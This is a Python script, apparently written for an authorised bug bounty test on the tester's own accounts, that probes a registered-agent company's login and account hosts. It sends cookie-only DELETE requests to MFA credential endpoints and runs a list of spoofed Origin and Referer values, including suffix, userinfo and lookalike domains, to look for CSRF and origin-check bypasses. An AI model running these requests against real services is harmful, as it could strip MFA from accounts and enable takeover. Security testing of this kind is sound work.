#!/usr/bin/env python3
"""Session 5 — MFA finding escalation battery (own accounts only, handle header).

E2: token-cookie auth acceptance + proxy reach of /auth/* via accounts host
E3: Origin validation bypass battery on cookie-authed state-changing endpoint
Evidence: runs/corporatetools/mfa-escalation-battery.json
"""
import json, time, requests, os

K = "https://id.northwestregisteredagent.com"
A = "https://accounts.northwestregisteredagent.com"
REALM = "northwestregisteredagent.com"
CID = "6f0d021a-ef48-48f1-955b-c3553aa25a5a"          # b@ email-2fa credential (ours)
OUT = "runs/corporatetools/mfa-escalation-battery.json"
H1 = "xxssrf"

def ck(label):
    d = json.load(open(f"secrets/nwra-{label}-cookies.json"))
    jar = {c["name"]: c["value"] for c in d
           if "northwestregisteredagent" in (c.get("domain") or "")}
    # NOTE: token/secure_token are the portal's own api-legacy HS256 JWTs (11h).
    # Do NOT overwrite them with Keycloak tokens — use exactly what the browser holds.
    return jar

res = {"captured": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()), "results": []}

def rec(test, r, note=""):
    res["results"].append({
        "test": test, "status": r.status_code,
        "allow_origin": r.headers.get("Access-Control-Allow-Origin"),
        "allow_headers": r.headers.get("Access-Control-Allow-Headers"),
        "body": r.text[:300], "note": note})
    print(f"[{r.status_code}] {test}  ACO={r.headers.get('Access-Control-Allow-Origin')}  {r.text[:120]}")

ca, cb = ck("a"), ck("b")

# ---------- E2: does the accounts host proxy the Keycloak /auth path? ----------
r = requests.delete(f"{A}/auth/realms/{REALM}/mfa/credentials/00000000-0000-0000-0000-000000000000",
                    headers={"Authorization": "Bearer x", "Origin": A, "X-HackerOne-Handle": H1},
                    timeout=20)
rec("E2_proxy_delete_accounts_host", r)

# ---------- E2b: DELETE with ONLY the JS-readable token cookie (no Bearer) ----------
for host, jar, who in ((K, cb, "b-own-cred"), (A, cb, "b-own-cred")):
    r = requests.delete(f"{host}/auth/realms/{REALM}/mfa/credentials/{CID}",
                        cookies=jar,
                        headers={"Origin": A, "X-HackerOne-Handle": H1,
                                 "Content-Type": "application/json"}, timeout=20)
    rec(f"E2b_cookie_only_delete_{who}_{host.split('//')[1].split('.')[0]}", r)

# ---------- E2c: token cookie as auth on the v3 API (deletion_methods, own data) ----------
r = requests.post(f"{A}/api/v3/client/person_emails/totp/deletion_methods",
                  cookies=cb,
                  headers={"Origin": A, "Content-Type": "application/json",
                           "X-HackerOne-Handle": H1},
                  json={"person_id": "59332ca7-0a85-4021-8b49-ea16f7c4ac36",
                        "email_address": "b@tolvix.xyz"}, timeout=20)
rec("E2c_v3_cookie_auth_deletion_methods", r)

# ---------- E3: Origin bypass battery (cookie auth, harmless GET-ish discovery first,
# then the SAME POST that cookie auth accepted in E2c — read-only discovery endpoint) ----------
origins = [
    "https://northwestregisteredagent.com",            # exact (expected pass)
    "https://accounts.northwestregisteredagent.com",   # exact subdomain (expected pass)
    "https://northwestregisteredagent.com.evil.tld",   # suffix attack
    "https://accounts.northwestregisteredagent.com.evil.tld",
    "https://northwestregisteredagent.com.evil.com.attacker.invalid",
    "https://evil.tld",                                # no match
    "null",                                            # sandboxed iframe
    "https://northwestregisteredagentcom.com",         # lookalike
    "https://accounts.northwestregisteredagent.com:8443",  # port variant
    "https://accounts.northwestregisteredagent.com.",  # trailing dot
    "https://EVIL.northwestregisteredagent.com",       # wildcard sub upper
    "https://northwestregisteredagent.com@evil.tld",   # userinfo trick
]
for o in origins:
    r = requests.post(f"{A}/api/v3/client/person_emails/totp/deletion_methods",
                      cookies=cb,
                      headers={"Origin": o, "Content-Type": "application/json",
                               "X-HackerOne-Handle": H1},
                      json={"person_id": "59332ca7-0a85-4021-8b49-ea16f7c4ac36",
                            "email_address": "b@tolvix.xyz"}, timeout=20)
    rec(f"E3_origin[{o}]", r)

# ---------- E3b: no Origin at all (top-level form posts send none) ----------
r = requests.post(f"{A}/api/v3/client/person_emails/totp/deletion_methods",
                  cookies=cb,
                  headers={"Content-Type": "application/json",
                           "X-HackerOne-Handle": H1},
                  json={"person_id": "59332ca7-0a85-4021-8b49-ea16f7c4ac36",
                        "email_address": "b@tolvix.xyz"}, timeout=20)
rec("E3b_no_origin_header", r)

# ---------- E3c: no Origin but attacker Referer (form-navigation CSRF shape) ----------
for ref in ("https://evil.tld/form", "https://evil.tld/northwestregisteredagent.com",
            "https://northwestregisteredagent.com.evil.tld/"):
    r = requests.post(f"{A}/api/v3/client/person_emails/totp/deletion_methods",
                      cookies=cb,
                      headers={"Referer": ref, "Content-Type": "application/json",
                               "X-HackerOne-Handle": H1},
                      json={"person_id": "59332ca7-0a85-4021-8b49-ea16f7c4ac36",
                            "email_address": "b@tolvix.xyz"}, timeout=20)
    rec(f"E3c_referer[{ref}]", r)

json.dump(res, open(OUT, "w"), indent=1)
os.chmod(OUT, 0o644)
print("saved", OUT)
